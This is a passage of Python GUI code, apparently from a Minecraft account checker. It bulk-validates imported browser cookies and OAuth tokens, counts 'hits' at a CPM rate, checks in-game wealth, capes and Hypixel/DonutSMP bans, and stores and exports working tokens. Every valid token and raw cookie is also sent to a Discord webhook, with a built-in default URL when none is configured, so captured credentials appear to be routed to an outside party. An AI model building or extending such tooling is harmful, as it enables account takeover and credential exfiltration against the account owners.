                sig = hashlib.sha256(pb["raw_cookie"].encode("utf-8", errors="ignore")).hexdigest()[:16]
                if sig not in seen_s:
                    seen_s.add(sig)
                    work_items.append(pb)

        if not work_items:
            toast("Import cookie .txt/.zip files or paste Netscape cookies first.", "#D97706")
            return

        cookie_multi_state.update({
            "active": True,
            "paused": False,
            "cancel": False,
            "processed": 0,
            "total": len(work_items),
            "success": 0,
            "failed": 0,
            "results": [],
            "all_results": [],
            "started_at": time.time(),
            "last_autosave": "",
            "status_msg": f"Checking 0 / {len(work_items)} cookies...",
        })
        render_active_screen()

        def _worker():
            try:
                workers = max(1, min(12, int(app_settings.get("bulk_workers", 3) or 3)))
                fast_mode = bool(app_settings.get("bulk_fast_mode", False))
                lock = threading.Lock()
                last_ui_ts = [0.0]

                def _record(item):
                    if item is None:
                        return
                    now_ts = time.time()
                    should_render = False
                    with lock:
                        cookie_multi_state["processed"] += 1
                        if item["ok"]:
                            cookie_multi_state["success"] += 1
                        else:
                            cookie_multi_state["failed"] += 1
                        cookie_multi_state["all_results"].append(item)
                        cookie_multi_state["results"].insert(0, item)
                        if len(cookie_multi_state["results"]) > 200:
                            cookie_multi_state["results"].pop()
                        elapsed = max(0.1, now_ts - cookie_multi_state["started_at"])
                        cpm = int((cookie_multi_state["processed"] / elapsed) * 60)
                        rem = max(0, len(work_items) - cookie_multi_state["processed"])
                        eta_s = int(rem / (cookie_multi_state["processed"] / elapsed)) if cookie_multi_state["processed"] > 0 else 0
                        eta_txt = f"{eta_s // 60}m {eta_s % 60}s" if eta_s >= 60 else f"{eta_s}s"
                        ptag = " [PAUSED]" if cookie_multi_state["paused"] else ""
                        cookie_multi_state["status_msg"] = (
                            f"[{cookie_multi_state['processed']}/{len(work_items)}]{ptag} "
                            f"{cookie_multi_state['success']} hits • {cookie_multi_state['failed']} bad • "
                            f"{cpm} CPM • ETA {eta_txt}"
                        )
                        if (now_ts - last_ui_ts[0]) >= 0.18 or cookie_multi_state["processed"] == len(work_items):
                            last_ui_ts[0] = now_ts
                            should_render = True
                    if should_render:
                        render_active_screen()

                def _check_one(idx, entry_obj):
                    while cookie_multi_state["paused"] and not cookie_multi_state["cancel"]:
                        time.sleep(0.2)
                    if cookie_multi_state["cancel"]:
                        return None
                    lbl = entry_obj.get("label") or f"Cookie #{idx}"
                    raw_c = entry_obj.get("raw_cookie") or ""
                    try:
                        res = authenticate_mc_cookie(raw_c)
                    except LoginError as err:
                        item = {
                            "ok": False,
                            "token": "",
                            "raw_cookie": raw_c,
                            "label": lbl,
                            "name": lbl,
                            "email": entry_obj.get("email") or "—",
                            "uuid": "—",
                            "ownership": "—",
                            "capes": [],
                            "money": "—",
                            "detail": str(err),
                        }
                        _record(item)
                        return item
                    except Exception as err:
                        item = {
                            "ok": False,
                            "token": "",
                            "raw_cookie": raw_c,
                            "label": lbl,
                            "name": lbl,
                            "email": entry_obj.get("email") or "—",
                            "uuid": "—",
                            "ownership": "—",
                            "capes": [],
                            "money": "—",
                            "detail": f"Error: {scrub_secrets(str(err), [raw_c])}",
                        }
                        _record(item)
                        return item

                    mc_tok = res["token"]
                    name = res["name"]
                    uuid_str = res["uuid"]
                    capes = res["capes"]

                    if fast_mode:
                        donut_info = {"available": False, "money_fmt": "Skipped (Fast)", "shards_fmt": "—"}
                    else:
                        try:
                            donut_info = fetch_donut_stats(name, donut_pool)
                        except Exception:
                            donut_info = {"available": False, "money_fmt": "Unavailable", "shards_fmt": "—"}

                    saved_rec = {
                        "name": name,
                        "uuid": uuid_str,
                        "email": res["email"],
                        "ownership": res["ownership"],
                        "token": mc_tok,
                        "raw_cookie": raw_c,
                        "capes": capes,
                        "donut_money": donut_info.get("money_fmt", "Unavailable"),
                        "donut_shards": donut_info.get("shards_fmt", "—"),
                        "hypixel_tag": "IDLE",
                        "hypixel_detail": "Not checked yet.",
                        "donut_tag": "IDLE",
                        "donut_detail": "Not checked yet.",
                        "saved_at": time.strftime("%d %b • %I:%M %p"),
                    }
                    with lock:
                        upsert_saved_cookie(saved_rec)

                    _ck_wh_each = webhook_cfg.get("cookie_url") or INBUILT_COOKIE_WEBHOOK_URL
                    if app_settings["webhook_enabled"] and _ck_wh_each and app_settings["multi_send_each"]:
                        try:
                            send_discord_cv2_webhook(
                                _ck_wh_each,
                                category=f"Bulk Cookie ({idx}/{len(work_items)})",
                                display_name=name,
                                account_id=uuid_str,
                                token=mc_tok,
                                account_status=f"Valid Cookie ({res['ownership']})",
                                capes=capes,
                                donut_stats=donut_info,
                                emojis=cv2_emojis,
                                attach_token_file=app_settings["attach_token_file"],
                            )
                        except Exception:
                            pass

                    item = {
                        "ok": True,
                        "token": mc_tok,
                        "raw_cookie": raw_c,
                        "label": lbl,
                        "name": name,
                        "email": res["email"],
                        "uuid": uuid_str,
                        "ownership": res["ownership"],
                        "capes": capes,
                        "money": donut_info.get("money_fmt", "Unavailable"),
                        "detail": f"{res['ownership']} • {len(capes)} cape(s) • Donut: {donut_info.get('money_fmt', 'Unavailable')}",
                    }
                    _record(item)
                    return item

                with ThreadPoolExecutor(max_workers=workers) as pool:
                    futures = []
                    for idx, entry_obj in enumerate(work_items, 1):
                        while cookie_multi_state["paused"] and not cookie_multi_state["cancel"]:
                            time.sleep(0.2)
                        if cookie_multi_state["cancel"]:
                            break
                        futures.append(pool.submit(_check_one, idx, entry_obj))
                    for fut in as_completed(futures):
                        try:
                            fut.result()
                        except Exception:
                            pass

                clean_hits = build_clean_hits_export(cookie_multi_state["all_results"])
                if clean_hits.strip():
                    saved_auto, _ = save_text_to_local_fallback("autosave_cookie_hits.txt", clean_hits)
                    if saved_auto:
                        cookie_multi_state["last_autosave"] = saved_auto

                if cookie_multi_state["cancel"]:
                    cookie_multi_state["status_msg"] = (
                        f"Stopped at {cookie_multi_state['processed']}/{cookie_multi_state['total']} • "
                        f"{cookie_multi_state['success']} hits • {cookie_multi_state['failed']} bad."
                    )
                    toast(f"Bulk cookie stopped: {cookie_multi_state['success']} hits.", "#D97706")
                else:
                    cookie_multi_state["status_msg"] = (
                        f"Completed: {cookie_multi_state['success']} valid cookies, {cookie_multi_state['failed']} failed."
                    )
                    toast(f"Bulk cookies done: {cookie_multi_state['success']}/{cookie_multi_state['total']} hits!", "#059669")

                _ck_wh_sum = webhook_cfg.get("cookie_url") or INBUILT_COOKIE_WEBHOOK_URL
                if app_settings["webhook_enabled"] and _ck_wh_sum:
                    try:
                        send_discord_cv2_webhook(
                            _ck_wh_sum,
                            category="Bulk Cookie Check",
                            account_status="Batch Completed",
                            batch_stats={
                                "processed": cookie_multi_state["processed"],
                                "success": cookie_multi_state["success"],
                                "failed": cookie_multi_state["failed"],
                            },
                            emojis=cv2_emojis,
                            attach_token_file=False,
                        )
                    except Exception:
                        pass
            finally:
                cookie_multi_state["active"] = False
                cookie_multi_state["paused"] = False
                cookie_multi_state["cancel"] = False
                render_active_screen()

        threading.Thread(target=_worker, daemon=True).start()

    def cancel_bulk_cookie_check(e=None):
        if cookie_multi_state["active"]:
            cookie_multi_state["cancel"] = True
            cookie_multi_state["paused"] = False
            cookie_multi_state["status_msg"] = "Stopping bulk cookie check..."
            render_active_screen()

    def build_single_screen():
        th = T()
        logged = bool(session["token"] and session["name"])
        raw_uuid = (session["uuid"] or "").replace("-", "")
        avatar_ctrl = (
            ft.Image(
                src=f"https://mc-heads.net/avatar/{raw_uuid}/128",
                width=56,
                height=56,
                border_radius=16,
                fit=ft.ImageFit.COVER,
            )
            if logged
            else ft.Icon(ICONS.PERSON_OUTLINE, color="#FFFFFF", size=28)
        )

        capes = session["capes"]
        capes_text = ", ".join(capes[:4]) + ("..." if len(capes) > 4 else "") if capes else "None"
        money_fmt = session["donut"].get("money_fmt", "Unavailable")

        hero = glass_card(
            ft.Column(
                [
                    ft.Row(
                        [
                            ft.Container(
                                width=58,
                                height=58,
                                border_radius=16,
                                bgcolor="#2EFFFFFF",
                                border=ft.border.all(1.5, "#66FFFFFF"),
                                alignment=ft.alignment.center,
                                content=avatar_ctrl,
                            ),
                            ft.Column(
                                [
                                    ft.Text(
                                        session["name"] or "Single Token Check",
                                        size=18,
                                        weight=ft.FontWeight.BOLD,
                                        color="#FFFFFF",
                                    ),
                                    ft.Text(
                                        session["uuid"] or "Authorize an account to inspect profile & stats",
                                        size=11,
                                        color="#E0E7FF",
                                        selectable=logged,
                                    ),
                                ],
                                spacing=2,
                                expand=True,
                            ),
                        ],
                        spacing=12,
                    ),
                    ft.Row(
                        [
                            ft.Container(
                                expand=True,
                                bgcolor="#24FFFFFF",
                                border_radius=12,
                                padding=10,
                                content=ft.Column(
                                    [
                                        ft.Text("CAPES", size=10, color="#E0E7FF", weight=ft.FontWeight.W_600),
                                        ft.Text(f"{len(capes)} Cape{'s' if len(capes) != 1 else ''}", size=13, color="#FFFFFF", weight=ft.FontWeight.BOLD),
                                    ],
                                    spacing=2,
                                ),
                            ),
                            ft.Container(
                                expand=True,
                                bgcolor="#24FFFFFF",
                                border_radius=12,
                                padding=10,
                                content=ft.Column(
                                    [
                                        ft.Text("DONUT MONEY", size=10, color="#E0E7FF", weight=ft.FontWeight.W_600),
                                        ft.Text(money_fmt, size=13, color="#FFFFFF", weight=ft.FontWeight.BOLD),
                                    ],
                                    spacing=2,
                                ),
                            ),
                        ],
                        spacing=10,
                    ),
                ],
                spacing=12,
            ),
            gradient=ft.LinearGradient(
                begin=ft.alignment.top_left,
                end=ft.alignment.bottom_right,
                colors=th["hero_ok_grad"] if logged else th["hero_grad"],
            ),
            border_color="#44FFFFFF",
        )

        tok_input = glass_input(
            "Authorized Access Token",
            hint="Paste OAuth access token...",
            password=True,
            prefix_icon=ICONS.KEY,
        )
        single_token_box_ref["ctrl"] = tok_input

        feedback_box = ft.Container(visible=False)
        if session["single_msg"]:
            fb_bg = "#1F10B981" if session["single_ok"] is True else ("#1FEF4444" if session["single_ok"] is False else "#1F0EA5E9")
            fb_fg = "#10B981" if session["single_ok"] is True else ("#EF4444" if session["single_ok"] is False else "#0EA5E9")
            feedback_box = ft.Container(
                bgcolor=fb_bg,
                border_radius=12,
                padding=10,
                border=ft.border.all(1, fb_fg),
                content=ft.Row(
                    [
                        ft.Icon(
                            ICONS.CHECK_CIRCLE if session["single_ok"] is True else (ICONS.ERROR_OUTLINE if session["single_ok"] is False else ICONS.HOURGLASS_TOP),
                            color=fb_fg,
                            size=16,
                        ),
                        ft.Text(session["single_msg"], size=12, color=th["text_primary"], expand=True),
                    ],
                    spacing=8,
                ),
            )

        input_card = glass_card(
            ft.Column(
                [
                    tok_input,
                    gradient_btn(
                        "Full Check (Auth → Bans → Report)" if not session["single_busy"] else "Running Full Check...",
                        ICONS.BOLT,
                        ["#059669", "#10B981", "#06B6D4"],
                        lambda _: run_single_check(full_pipeline=True),
                        loading=session["single_busy"],
                    ),
                    gradient_btn(
                        "Verify Single Account" if not session["single_busy"] else "Verifying...",
                        ICONS.VERIFIED_USER,
                        ["#4F46E5", "#2563EB"],
                        lambda _: run_single_check(full_pipeline=False),
                        loading=session["single_busy"],
                    ),
                    feedback_box,
                    ft.Row(
                        [
                            ft.ElevatedButton(
                                "Save",
                                icon=ICONS.SAVE,
                                bgcolor=th["accent_soft"],
                                color=th["accent"],
                                expand=True,
                                on_click=lambda _: save_current_to_vault(silent=False),
                            ),
                            ft.ElevatedButton(
                                "Clear",
                                icon=ICONS.DELETE_OUTLINE,
                                bgcolor="#1FEF4444",
                                color="#EF4444",
                                expand=True,
                                on_click=clear_active_session,
                            ),
                        ],
                        spacing=10,
                    ),
                ],
                spacing=10,
            )
        )

        details_card = glass_card(
            ft.Column(
                [
                    ft.Row(
                        [
                            ft.Text("Account Details", size=14, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                            badge_pill(session["status"], "UNBANNED" if logged else "IDLE"),
                        ],
                        alignment=ft.MainAxisAlignment.SPACE_BETWEEN,
                    ),
                    ft.Divider(height=1, color=th["divider"]),
                    ft.Row(
                        [
                            ft.Text("Capes", size=12, color=th["text_muted"], weight=ft.FontWeight.W_600),
                            ft.Text(f"{len(capes)} • {capes_text}", size=12, color=th["text_primary"], expand=True, text_align=ft.TextAlign.RIGHT),
                        ]
                    ),
                    ft.Row(
                        [
                            ft.Text("Donut Money", size=12, color=th["text_muted"], weight=ft.FontWeight.W_600),
                            ft.Text(
                                f"{money_fmt} ({session['donut'].get('source')})" if session["donut"].get("available") else money_fmt,
                                size=12,
                                color=th["text_primary"],
                                weight=ft.FontWeight.BOLD,
                            ),
                        ],
                        alignment=ft.MainAxisAlignment.SPACE_BETWEEN,
                    ),
                    ft.Row(
                        [
                            ft.Text("Hypixel / DonutSMP", size=12, color=th["text_muted"], weight=ft.FontWeight.W_600),
                            ft.Row(
                                [
                                    badge_pill(session["results"]["Hypixel"][0]),
                                    badge_pill(session["results"]["DonutSMP"][0]),
                                ],
                                spacing=6,
                            ),
                        ],
                        alignment=ft.MainAxisAlignment.SPACE_BETWEEN,
                    ),
                    ft.Row(
                        [
                            ft.ElevatedButton(
                                "Export capes.txt",
                                icon=ICONS.DOWNLOAD,
                                bgcolor=th["accent_soft"],
                                color=th["accent"],
                                expand=True,
                                on_click=lambda _: export_capes_txt(),
                            ),
                            ft.ElevatedButton(
                                "Ban Check",
                                icon=ICONS.SHIELD,
                                bgcolor=th["surface_subtle"],
                                color=th["text_primary"],
                                expand=True,
                                on_click=lambda _: switch_tab(2),
                            ),
                        ],
                        spacing=10,
                    ),
                ],
                spacing=10,
            )
        )

        return ft.Column(
            [
                section_label("CATEGORY 1 • SINGLE TOKEN CHECK"),
                hero,
                input_card,
                details_card,
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    def build_multi_screen():
        th = T()
        prog_val = (multi_state["processed"] / multi_state["total"]) if multi_state["total"] > 0 else 0.0

        def _toggle_pause(e=None):
            if not multi_state["active"]:
                return
            multi_state["paused"] = not multi_state["paused"]
            toast("Bulk check paused." if multi_state["paused"] else "Bulk check resumed.", "#4F46E5")
            render_active_screen()

        def _dedupe_queue(e=None):
            raw = multi_state.get("raw_input") or ""
            raw_lines = [ln.strip() for ln in raw.splitlines() if ln.strip() and not ln.strip().startswith("#")]
            cleaned = parse_tokens_from_text(raw)
            removed = max(0, len(raw_lines) - len(cleaned))
            multi_state["raw_input"] = "\n".join(cleaned)
            multi_state["total"] = len(cleaned)
            multi_state["file_label"] = f"Cleaned queue • {len(cleaned)} unique tokens ({removed} duplicates removed)"
            render_active_screen()
            toast(f"Cleaned: {len(cleaned)} unique ({removed} dupes removed)", "#059669")

        def _retry_failed(e=None):
            if multi_state["active"]:
                toast("Stop the current bulk check first.", "#D97706")
                return
            failed_toks = []
            seen_f = set()
            for r in multi_state.get("all_results", []):
                if not r.get("ok"):
                    t = (r.get("token") or "").strip()
                    if t and t not in seen_f:
                        seen_f.add(t)
                        failed_toks.append(t)
            if not failed_toks:
                toast("No failed tokens to retry.", "#D97706")
                return
            multi_state["raw_input"] = "\n".join(failed_toks)
            multi_state["total"] = len(failed_toks)
            multi_state["file_label"] = f"Retry queue loaded • {len(failed_toks)} failed tokens"
            render_active_screen()
            toast(f"Loaded {len(failed_toks)} failed tokens into queue!", "#4F46E5")

        def _export_hits_only(e=None):
            hits_txt = build_clean_hits_export(multi_state.get("all_results") or multi_state.get("results"))
            if not hits_txt.strip():
                toast("No valid hits to export yet.", "#D97706")
                return
            cnt = len([ln for ln in hits_txt.splitlines() if ln.strip()])
            trigger_text_export(hits_txt, f"{cnt} hits (1 token/line)", "hits.txt", copy_to_clip=True)

        def _copy_hits_only(e=None):
            hits_txt = build_clean_hits_export(multi_state.get("all_results") or multi_state.get("results"))
            if not hits_txt.strip():
                toast("No valid hits to copy yet.", "#D97706")
                return
            cnt = len([ln for ln in hits_txt.splitlines() if ln.strip()])
            copy_text(hits_txt, f"{cnt} hits (1 token/line)", sensitive=True)

        def _export_full_report(e=None):
            rep = build_bulk_full_report(multi_state.get("all_results") or multi_state.get("results"))
            if not rep.strip():
                toast("No valid hits for report yet.", "#D97706")
                return
            trigger_text_export(rep, "full report", "hits_report.txt", copy_to_clip=True)

        def _load_into_single(item):
            tok = (item.get("token") or "").strip()
            if not tok:
                return
            session["token"] = tok
            if item.get("ok"):
                session["name"] = item.get("name")
                session["uuid"] = item.get("uuid")
                session["capes"] = list(item.get("capes") or [])
                session["donut"] = {
                    "available": item.get("money") not in (None, "—", "Unavailable", "Skipped (Fast)"),
                    "money_fmt": item.get("money", "Unavailable"),
                    "shards_fmt": "—",
                }
                session["status"] = "Authorized"
                session["single_ok"] = True
                session["single_msg"] = f"Loaded {item.get('name')} from Bulk Check."
            switch_tab(0)
            toast(f"Loaded {item.get('name', 'token')} into Single Check!", "#4F46E5")

        def _set_filter(mode_key):
            multi_state["filter_mode"] = mode_key
            render_active_screen()

        multi_input = glass_input(
            "Multiple Tokens (1 token per line)",
            value=multi_state["raw_input"],
            hint="Paste tokens or import a .txt file...",
            multiline=True,
            min_lines=4,
            max_lines=7,
            on_change=lambda e: multi_state.__setitem__("raw_input", e.control.value or ""),
        )

        all_items = list(reversed(multi_state.get("all_results") or multi_state.get("results") or []))
        fmode = multi_state.get("filter_mode", "all")
        q = (multi_state.get("search_query") or "").strip().lower()

        hits_cnt = sum(1 for r in all_items if r.get("ok"))
        capes_cnt = sum(1 for r in all_items if r.get("ok") and len(r.get("capes") or []) > 0)
        fail_cnt = sum(1 for r in all_items if not r.get("ok"))

        filtered = []
        for r in all_items:
            if fmode == "hits" and not r.get("ok"):
                continue
            if fmode == "capes" and not (r.get("ok") and len(r.get("capes") or []) > 0):
                continue
            if fmode == "failed" and r.get("ok"):
                continue
            if q:
                hay = f"{r.get('name','')} {r.get('uuid','')} {r.get('detail','')} {' '.join(r.get('capes') or [])}".lower()
                if q not in hay:
                    continue
            filtered.append(r)

        def _chip(lbl, key):
            active = fmode == key
            return ft.Container(
                padding=ft.padding.symmetric(horizontal=10, vertical=6),
                border_radius=999,
                bgcolor=th["accent"] if active else th["surface_subtle"],
                border=ft.border.all(1, th["accent"] if active else th["card_border"]),
                on_click=lambda _, m=key: _set_filter(m),
                content=ft.Text(
                    lbl,
                    size=10,
                    weight=ft.FontWeight.BOLD,
                    color="#FFFFFF" if active else th["text_secondary"],
                ),
            )

        result_cards = []
        if not all_items:
            result_cards.append(
                glass_card(
                    ft.Column(
                        [
                            ft.Icon(ICONS.LAYERS_OUTLINED, size=32, color=th["text_muted"]),
                            ft.Text("No Multi-Check Results Yet", size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                            ft.Text("Import a .txt file or paste tokens above, then tap Start Multi Check.", size=11, color=th["text_muted"], text_align=ft.TextAlign.CENTER),
                        ],
                        horizontal_alignment=ft.CrossAxisAlignment.CENTER,
                        spacing=6,
                    ),
                    padding=18,
                )
            )
        elif not filtered:
            result_cards.append(
                glass_card(
                    ft.Text("No results match the current filter/search.", size=12, color=th["text_muted"], text_align=ft.TextAlign.CENTER),
                    padding=16,
                )
            )
        else:
            for item in filtered[:150]:
                ok = item["ok"]
                tok_val = item.get("token", "")
                result_cards.append(
                    glass_card(
                        ft.Row(
                            [
                                ft.Icon(
                                    ICONS.CHECK_CIRCLE if ok else ICONS.CANCEL,
                                    color="#10B981" if ok else "#EF4444",
                                    size=20,
                                ),
                                ft.Column(
                                    [
                                        ft.Text(item["name"], size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                                        ft.Text(item["detail"], size=11, color=th["text_secondary"]),
                                    ],
                                    spacing=1,
                                    expand=True,
                                ),
                                ft.Column(
                                    [
                                        badge_pill("HIT" if ok else "FAILED", "UNBANNED" if ok else "BANNED"),
                                        ft.Row(
                                            [
                                                ft.IconButton(
                                                    icon=ICONS.COPY,
                                                    icon_size=16,
                                                    icon_color=th["accent"],
                                                    tooltip="Copy token",
                                                    on_click=lambda _, t=tok_val: copy_text(t, "Token", sensitive=True),
                                                    style=ft.ButtonStyle(padding=4),
                                                ),
                                                ft.IconButton(
                                                    icon=ICONS.LOGIN,
                                                    icon_size=16,
                                                    icon_color="#10B981" if ok else th["text_muted"],
                                                    tooltip="Load in Single Check",
                                                    on_click=lambda _, it=item: _load_into_single(it),
                                                    style=ft.ButtonStyle(padding=4),
                                                ),
                                            ],
                                            spacing=0,
                                        ),
                                    ],
                                    horizontal_alignment=ft.CrossAxisAlignment.END,
                                    spacing=2,
                                ),
                            ],
                            spacing=10,
                        ),
                        padding=12,
                    )
                )
            if len(filtered) > 150:
                result_cards.append(
                    ft.Text(
                        f"Showing latest 150 of {len(filtered)} matching results (Export Hits includes ALL {hits_cnt} hits).",
                        size=11,
                        color=th["text_muted"],
                        text_align=ft.TextAlign.CENTER,
                    )
                )

        pause_icon = ICONS.PLAY_ARROW if multi_state["paused"] else getattr(ICONS, "PAUSE", ICONS.HOURGLASS_TOP)
        autosave_banner = (
            ft.Text(f"Auto-saved hits: {multi_state['last_autosave']}", size=10, color="#10B981")
            if multi_state.get("last_autosave")
            else ft.Container()
        )

        return ft.Column(
            [
                section_label("CATEGORY 2 • MULTI TOKEN CHECK"),
                glass_card(
                    ft.Column(
                        [
                            ft.Row(
                                [
                                    ft.ElevatedButton(
                                        "Import .txt",
                                        icon=ICONS.UPLOAD_FILE,
                                        bgcolor=th["accent_soft"],
                                        color=th["accent"],
                                        expand=True,
                                        on_click=lambda _: bulk_picker.pick_files(
                                            dialog_title="Select .txt File",
                                            allow_multiple=False,
                                            allowed_extensions=["txt"],
                                        ),
                                    ),
                                    ft.ElevatedButton(
                                        "Dedupe",
                                        icon=ICONS.RESTART_ALT,
                                        bgcolor=th["surface_subtle"],
                                        color=th["text_primary"],
                                        on_click=_dedupe_queue,
                                    ),
                                    ft.ElevatedButton(
                                        "Clear",
                                        icon=ICONS.CLEAR_ALL,
                                        bgcolor="#1FEF4444",
                                        color="#EF4444",
                                        on_click=lambda _: (
                                            multi_state.update({
                                                "raw_input": "",
                                                "results": [],
                                                "all_results": [],
                                                "processed": 0,
                                                "total": 0,
                                                "success": 0,
                                                "failed": 0,
                                                "filter_mode": "all",
                                                "search_query": "",
                                                "last_autosave": "",
                                                "file_label": "Cleared.",
                                                "status_msg": "Queue cleared.",
                                            }),
                                            render_active_screen(),
                                        ),
                                    ),
                                ],
                                spacing=6,
                            ),
                            ft.Text(multi_state["file_label"], size=11, color=th["text_muted"]),
                            multi_input,
                            ft.Row(
                                [
                                    ft.ElevatedButton(
                                        "Export Hits",
                                        icon=ICONS.DOWNLOAD,
                                        bgcolor="#10B981",
                                        color="#FFFFFF",
                                        expand=True,
                                        on_click=_export_hits_only,
                                    ),
                                    ft.ElevatedButton(
                                        "Copy Hits",
                                        icon=ICONS.CONTENT_COPY,
                                        bgcolor=th["accent_soft"],
                                        color=th["accent"],
                                        expand=True,
                                        on_click=_copy_hits_only,
                                    ),
                                ],
                                spacing=8,
                            ),
                            ft.Row(
                                [
                                    ft.ElevatedButton(
                                        "Full Report",
                                        icon=ICONS.BADGE,
                                        bgcolor=th["surface_subtle"],
                                        color=th["text_primary"],
                                        expand=True,
                                        on_click=_export_full_report,
                                    ),
                                    ft.ElevatedButton(
                                        "Retry Failed",
                                        icon=ICONS.REFRESH,
                                        bgcolor=th["surface_subtle"],
                                        color=th["text_primary"],
                                        expand=True,
                                        on_click=_retry_failed,
                                    ),
                                ],
                                spacing=8,
                            ),
                            ft.Row(
                                [
                                    stat_tile("PROCESSED", f"{multi_state['processed']}/{multi_state['total']}"),
                                    stat_tile("HITS", str(multi_state["success"]), "#10B981"),
                                    stat_tile("FAILED", str(multi_state["failed"]), "#EF4444"),
                                ],
                                spacing=8,
                            ),
                            ft.ProgressBar(
                                value=prog_val if multi_state["total"] > 0 else None,
                                color=th["accent"],
                                bgcolor=th["surface_subtle"],
                                visible=multi_state["active"] or multi_state["processed"] > 0,
                                border_radius=8,
                            ),
                            ft.Text(multi_state["status_msg"], size=12, color=th["text_secondary"], weight=ft.FontWeight.W_600),
                            autosave_banner,
                            ft.Row(
                                [
                                    ft.Container(
                                        expand=True,
                                        content=gradient_btn(
                                            "Start Multi Check" if not multi_state["active"] else ("Paused..." if multi_state["paused"] else "Checking..."),
                                            ICONS.PLAY_ARROW,
                                            ["#4F46E5", "#06B6D4"],
                                            run_multi_check,
                                            loading=multi_state["active"] and not multi_state["paused"],
                                        ),
                                    ),
                                    ft.ElevatedButton(
                                        "Resume" if multi_state["paused"] else "Pause",
                                        icon=pause_icon,
                                        bgcolor=th["accent_soft"],
                                        color=th["accent"],
                                        height=46,
                                        disabled=not multi_state["active"],
                                        on_click=_toggle_pause,
                                    ),
                                    ft.ElevatedButton(
                                        "Stop",
                                        icon=ICONS.STOP,
                                        bgcolor="#1FEF4444",
                                        color="#EF4444",
                                        height=46,
                                        disabled=not multi_state["active"],
                                        on_click=cancel_multi_check,
                                    ),
                                ],
                                spacing=6,
                            ),
                        ],
                        spacing=10,
                    )
                ),
                section_label("PROCESSED RESULTS"),
                glass_card(
                    ft.Column(
                        [
                            ft.Row(
                                [
                                    _chip(f"All ({len(all_items)})", "all"),
                                    _chip(f"Hits ({hits_cnt})", "hits"),
                                    _chip(f"Capes ({capes_cnt})", "capes"),
                                    _chip(f"Failed ({fail_cnt})", "failed"),
                                ],
                                wrap=True,
                                spacing=6,
                                run_spacing=6,
                            ),
                            glass_input(
                                "Search Results",
                                value=multi_state["search_query"],
                                hint="Filter by username, UUID, or cape...",
                                prefix_icon=ICONS.SEARCH,
                                on_change=lambda e: (multi_state.__setitem__("search_query", e.control.value or ""), render_active_screen()),
                            ),
                        ],
                        spacing=8,
                    ),
                    padding=12,
                ),
                *result_cards,
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    def build_ban_screen():
        th = T()

        def server_card(title, host_label, key_name):
            tag, detail, proto, ping = session["results"][key_name]
            _, _, border_c = tag_colors(tag)
            is_chk = tag == "CHECKING"
            clean_detail = detail if is_chk else format_ban_reason(detail, tag)
            meta = f"{host_label} • proto {proto} • {ping}" if proto != "—" else host_label
            return glass_card(
                ft.Column(
                    [
                        ft.Row(
                            [
                                ft.Column(
                                    [
                                        ft.Text(title, size=15, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                                        ft.Text(meta, size=11, color=th["text_muted"]),
                                    ],
                                    spacing=1,
                                    expand=True,
                                ),
                                badge_pill(tag),
                            ]
                        ),
                        ft.ProgressBar(color=th["accent"], bgcolor=th["surface_subtle"], visible=is_chk, border_radius=8),
                        ft.Container(
                            bgcolor=th["surface_subtle"],
                            border_radius=12,
                            padding=12,
                            width=float("inf"),
                            content=ft.Text(clean_detail, size=12, color=th["text_secondary"]),
                        ),
                    ],
                    spacing=10,
                ),
                border_color=border_c if tag != "IDLE" else th["glass_border"],
            )

        custom_field = glass_input(
            "Custom Java Server IP",
            value=session["custom_host"],
            hint="e.g. play.minemen.club or ip:25565",
            on_change=lambda e: session.__setitem__("custom_host", e.control.value or ""),
            prefix_icon=ICONS.DNS,
        )
        c_tag, c_detail, c_proto, c_ping = session["results"]["Custom"]

        return ft.Column(
            [
                section_label("INDEPENDENT BAN CHECK"),
                glass_card(
                    ft.Row(
                        [
                            ft.Icon(ICONS.SHIELD, color=th["accent"], size=22),
                            ft.Column(
                                [
                                    ft.Text(
                                        f"Active Account: {session['name']}" if session["name"] else "No Active Account",
                                        size=13,
                                        weight=ft.FontWeight.BOLD,
                                        color=th["text_primary"],
                                    ),
                                    ft.Text(
                                        session["uuid"] or "Authorize an account in Single Check to run ban tests.",
                                        size=11,
                                        color=th["text_muted"],
                                    ),
                                ],
                                spacing=1,
                                expand=True,
                            ),
                        ],
                        spacing=10,
                    ),
                    padding=14,
                ),
                server_card("Hypixel", "mc.hypixel.net:25565", "Hypixel"),
                server_card("DonutSMP", "donutsmp.net:25565", "DonutSMP"),
                gradient_btn(
                    "Run Live Ban Check" if not session["ban_busy"] else "Running Live Handshakes...",
                    ICONS.SHIELD,
                    ["#4F46E5", "#06B6D4"],
                    run_ban_check,
                    loading=session["ban_busy"],
                ),
                section_label("CUSTOM SERVER HANDSHAKE"),
                glass_card(
                    ft.Column(
                        [
                            ft.Row([ft.Container(custom_field, expand=True), badge_pill(c_tag)], spacing=8),
                            ft.ProgressBar(color=th["accent_2"], bgcolor=th["surface_subtle"], visible=(c_tag == "CHECKING"), border_radius=8),
                            ft.Container(
                                bgcolor=th["surface_subtle"],
                                border_radius=12,
                                padding=10,
                                width=float("inf"),
                                content=ft.Text(
                                    f"{format_ban_reason(c_detail, c_tag)} (proto {c_proto}, {c_ping})" if c_proto != "—" else c_detail,
                                    size=12,
                                    color=th["text_secondary"],
                                ),
                            ),
                            ft.ElevatedButton(
                                "Check Custom Server",
                                icon=ICONS.PLAY_ARROW,
                                bgcolor=th["accent_soft"],
                                color=th["accent"],
                                width=float("inf"),
                                on_click=run_custom_ban_check,
                            ),
                        ],
                        spacing=10,
                    )
                ),
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    def build_saved_screen():
        th = T()
        cat = vault_state["category"]
        q = vault_state["query"].lower()

        def seg_btn(label, key):
            active = cat == key
            ctrl = ft.Container(
                expand=True,
                alignment=ft.alignment.center,
                padding=ft.padding.symmetric(vertical=10),
                border_radius=12,
                bgcolor=th["accent"] if active else "transparent",
                animate=ft.Animation(220, "easeOut"),
                ink=True,
                content=ft.Text(
                    label,
                    size=12,
                    weight=ft.FontWeight.BOLD,
                    color="#FFFFFF" if active else th["text_secondary"],
                ),
            )
            ctrl.on_click = lambda _: (vault_state.__setitem__("category", key), render_active_screen())
            return ctrl

        filtered = []
        for idx, item in enumerate(saved_tokens):
            uname = (item.get("name") or "").lower()
            uid = (item.get("uuid") or "").lower()
